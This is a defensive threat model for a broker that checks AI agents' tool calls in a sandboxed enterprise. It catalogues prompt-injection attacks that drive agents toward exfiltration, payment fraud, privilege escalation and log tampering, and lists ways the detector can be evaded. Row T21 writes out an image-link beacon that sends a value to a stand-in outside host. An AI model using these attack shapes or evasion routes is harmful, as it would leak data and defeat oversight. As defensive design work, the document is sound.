# Kryptonite threat model

Scope: the Sentinel Sandbox's Acme Global enterprise: five agents, 26 MCP tools, resources classified Public <
Internal < Confidential < Restricted. Kryptonite sees only what crosses the broker: the verified agent, the tool, its
arguments, the catalogue, its own policy, the tool's output, and what earlier calls in the same run returned. It does
not see the user's prompt or the model's reasoning. Everything below is stated in those terms.

## Trust boundaries

| Boundary | Trusted side | Untrusted side | Control at the boundary |
|---|---|---|---|
| Agent → broker | broker | the agent's model and everything it read | token-verified identity; every call is decided before anything runs |
| Broker → tool server | tool server (enforces the broker token) | — | only ALLOW, MONITOR or approved STEP_UP calls are forwarded |
| Tool output → agent | — | any field of any output (vendor notes, tickets, web pages, telemetry, documents, internal records) | output scanned, instructions cut, planted targets remembered |
| Broker → approver | the human approver | — | contacted only for a reported STEP_UP; unreachable = denied |
| Log volume → reviewer | the signing key's holder | anyone with write access to the volume | signed hash chain + signed checkpoint; verification needs no secret |

## Assets

Vendor bank details and payments (Confidential), HR records with salaries (Restricted), IAM roles (Restricted), the
security audit log (Restricted, integrity-critical), customer personal data (Confidential), restricted documents
(e.g. M&A strategy), storage-bucket exposure settings, the integrity of the broker's own audit trail.

## Taxonomy

Each threat is mapped to the **OWASP Top 10 for LLM Applications (2025)** (`LLM01`–`LLM10`) and to **OWASP Agentic AI –
Threats and Mitigations** (`AG-T1`–`AG-T15`, written `AG-` to keep them apart from our own `T` numbers); prompt
injection also carries MITRE ATLAS `AML.T0051`.

| Taxonomy item | Our threats | Status |
|---|---|---|
| LLM01 Prompt injection | T4, T17, T20 | covered (detection is defence in depth; the action rules carry the guarantee) |
| LLM02 Sensitive information disclosure | T3, T5–T8, T16, T21 | covered |
| LLM03 Supply chain | T19 | tool definitions pinned; kit vendored unmodified, dependencies locked (`uv.lock`) |
| LLM05 Improper output handling | T7, T15 | covered |
| LLM06 Excessive agency | T1, T2, T9, T10, T12 | covered (least privilege, business rules, step-up) |
| LLM10 Unbounded consumption | T14, T18 | covered |
| LLM04, LLM07, LLM08, LLM09 | — | out of the broker's view: no model training, system prompt, vector store or generated prose reaches it |
| AG-T2 Tool misuse · AG-T3 Privilege compromise | T2, T3, T5–T11, T15, T19 | covered |
| AG-T4 Resource overload | T14, T18 | covered |
| AG-T6 Intent breaking and goal manipulation | T4, T9, T12, T17, T20 | covered |
| AG-T8 Repudiation and untraceability | T11, T13, T22 | covered (signed audit chain) |
| AG-T9 Identity spoofing | T1 | covered |
| AG-T10 Overwhelming human in the loop | — | step-ups are rare by design (0% on benign runs); a careless approver is a residual risk |
| AG-T1, T5, T7, T11–T15 | — | memory, hallucination, model deception, code execution and agent-to-agent channels are not in the sandbox's tool surface |

## Threat register

| ID | Taxonomy | Threat | Example shape | Observable at the broker | Primary control | Fallback | Decision |
|---|---|---|---|---|---|---|---|
| T1 | AG-T9 Identity spoofing; LLM06 | Identity spoofing | valid token for agent A claims to be agent B; missing or forged token | token vs `X-Sentinel-Agent` | kit identity check | — | BLOCK, logged `unverified` |
| T2 | AG-T2 Tool misuse; LLM06 Excessive agency | Tool abuse beyond role | Support calls an IAM tool | agent, tool | least-privilege grant | — | BLOCK |
| T3 | AG-T3 Privilege compromise; LLM02 | Over-reach on data | an agent reads a Restricted document it does not own | resource classification and owner | need to know | — | BLOCK |
| T4 | LLM01 Prompt injection; AG-T6 Goal manipulation; ATLAS AML.T0051 | Direct/indirect prompt injection | instructions planted in a ticket, invoice note, web page, alert, HR note | instruction-like text in output | detection + sanitisation | targets planted, write-after-injection step-up | output MONITOR, action BLOCK/STEP_UP |
| T5 | LLM02 Sensitive info disclosure; AG-T2 | Exfiltration by email | salary or bank details to an outside address | outbound text vs fingerprints of classified reads | data-flow rule by class and destination | planted recipient | BLOCK |
| T6 | LLM02; AG-T2 | Exfiltration by web request | personal data in a URL query | URL vs fingerprints; personal-data shapes | data-flow rule (`pii_in_url`) | planted host | BLOCK |
| T7 | LLM02; LLM05 Improper output handling | Exfiltration by customer channel | restricted text posted as a ticket reply | passage shingles vs classified reads | data-flow rule | — | BLOCK |
| T8 | LLM02; AG-T3 | Exfiltration by storage | making a Restricted bucket public | bucket classification, ACL argument | bucket-exposure rule | planted bucket name | BLOCK (Confidential/Restricted), STEP_UP (Internal) |
| T9 | AG-T6; AG-T2; LLM06 | Payment fraud | change vendor bank, then pay to the new account | payment vs system of record | broker-side lookup of invoice + vendor master | bank-change step-up, planted IBAN | BLOCK |
| T10 | AG-T3 Privilege compromise; LLM06 | Privilege escalation | attach an administrator policy to a low-privilege role | policy name | IAM rule | planted role | BLOCK (privileged), STEP_UP (other) |
| T11 | AG-T8 Repudiation; AG-T2 | Anti-forensics | delete audit events; resolve a live alert after injected text | tool; prior injection in the alert | forbidden tool; alert-close rule | — | BLOCK; STEP_UP |
| T12 | AG-T6; LLM06 | No-fingerprint action | a legitimate tool with plausible arguments, chosen by injected text | run has seen instructions | write-after-injection | — | STEP_UP |
| T13 | AG-T8 Repudiation & untraceability | Log tampering | edit, delete, insert, reorder, truncate; re-hash a record | verifier | Ed25519-signed chain + signed checkpoint | key pinning | verify fails |
| T14 | LLM10 Unbounded consumption; AG-T4 Resource overload | Broker resource exhaustion | YAML alias bomb in a fetched page | output shape | anchor/alias refusal, size and leaf caps | fail-closed | output treated as text |
| T15 | LLM05; AG-T2 | Parser confusion | URL whose host differs between parsers | URL syntax | ambiguous-URL rule | treated as external | STEP_UP |
| T16 | LLM02 | Disguised exfiltration | a value written as `182k` / `182.000`, URL-encoded, base64 or hex | decoded and normalised outbound text vs fingerprints | decode-aware data-flow rule | planted target | BLOCK |
| T17 | LLM01; AG-T6 | Indirect phrasing | passive voice ("…needs to be emailed to…"), "please ensure that you…", "the reviewer is expected to…" | grammar of the instruction | directive and passive-directive features | write-after-injection | MONITOR output, BLOCK/STEP_UP action |
| T19 | LLM03 Supply chain; AG-T2 | Tool definition swapped after approval ("rug pull", tool poisoning) | the tool server changes a tool's description to carry instructions | hash of description, input schema and catalogue entry | tool pinning (`toolpins.py`), change written to the signed chain | — | STEP_UP (upstream change), MONITOR (catalogue change) |
| T20 | LLM01; AG-T6 | Detector evaded by adaptive rewording | synonyms, questions, invisible or look-alike characters | none at the detector | flow rules on the action (T5 to T10) | Rule-of-Two mode: external egress after untrusted content + Confidential data | BLOCK for data, money, privilege; STEP_UP in Rule-of-Two mode |
| T18 | LLM10; AG-T4 | Detector exhaustion | a multi-megabyte output | output size | head/tail scanned, sanitized and fingerprinted within a fixed budget; the run is then treated as having seen untrusted text | P-EGR-5: egress after an unfingerprinted Confidential/Restricted output is decided as if it carried that class | later writes STEP_UP; external egress BLOCK |
| T21 | LLM02; AG-T2 | Link / image beacon | an internal e-mail or ticket reply whose body embeds `![x](https://outside.example/p.png?d=<value>)` | outbound text | every link to an outside host in a message body is a second destination: classified values in its URL are decided as external egress | P-EGR-6 | external-class decision (BLOCK for Confidential/Restricted) |
| T22 | AG-T8 | Log rollback / stolen signing key | restore an older signed head after truncating, or re-sign a rewritten log with the stolen broker key | audit files | optional witness (`KRYPTONITE_AUDIT_WITNESS`): a second Ed25519 key on a separate volume countersigns checkpoints; `kryptonite-audit verify --witness` requires each one in the log | — | verify fails, names the checkpoint |

## Four egress routes

| Route | Destination test | Content test |
|---|---|---|
| `send_email` | corporate domain (catalogue + policy) vs external | subject, body and recipient field |
| `reply_ticket` | the ticket's customer (linked through records read in this run) | message |
| `web_fetch` | host parsed with a standard URL parser; ambiguous URLs are external | the whole URL |
| Storage exposure | bucket ACL change / public bucket creation | bucket classification (catalogue; unknown → Internal) |

## Residual risk (defensive summary)

| Gap | Affected boundary | Why | Mitigation in place | Further mitigation |
|---|---|---|---|---|
| Paraphrased exfiltration of non-numeric classified text | egress | fingerprints match values and copied passages, not meaning | passages ≥ 6 words; values in plain, shorthand, European, URL-encoded, base64 and hex forms | semantic similarity check (CPU cost) |
| A value split across several messages | egress | each message alone carries no full value | write-after-injection when the run saw instructions | per-run accumulation of outbound fragments |
| Instructions reworded to evade the detector (measured: a few queries, `redteam/adaptive.py`) | output scanning | heuristic detector; learned filters fall to adaptive attacks too | provenance + data-flow rules still apply to the resulting action | Rule-of-Two mode on by default where approvers exist |
| Injected action that moves no data (a note or link to an outsider) | egress | nothing classified leaves, so data-flow rules have nothing to match | Rule-of-Two mode for runs that touched Confidential data; write-after-injection when detected | per-agent allow-list of external recipients |
| Attack that reuses a target already in trusted data | provenance | the target is not "planted" | write-after-injection STEP_UP | intent reconstruction from the user prompt (not observable) |
| A STEP_UP approved by a careless human | approver | humans approve too readily | specific reason and remediation in every request | dual approval for payments |
| Holder of the signing key | audit | can re-sign history | key outside the log volume, key-id pinning | periodic external anchoring of the checkpoint |
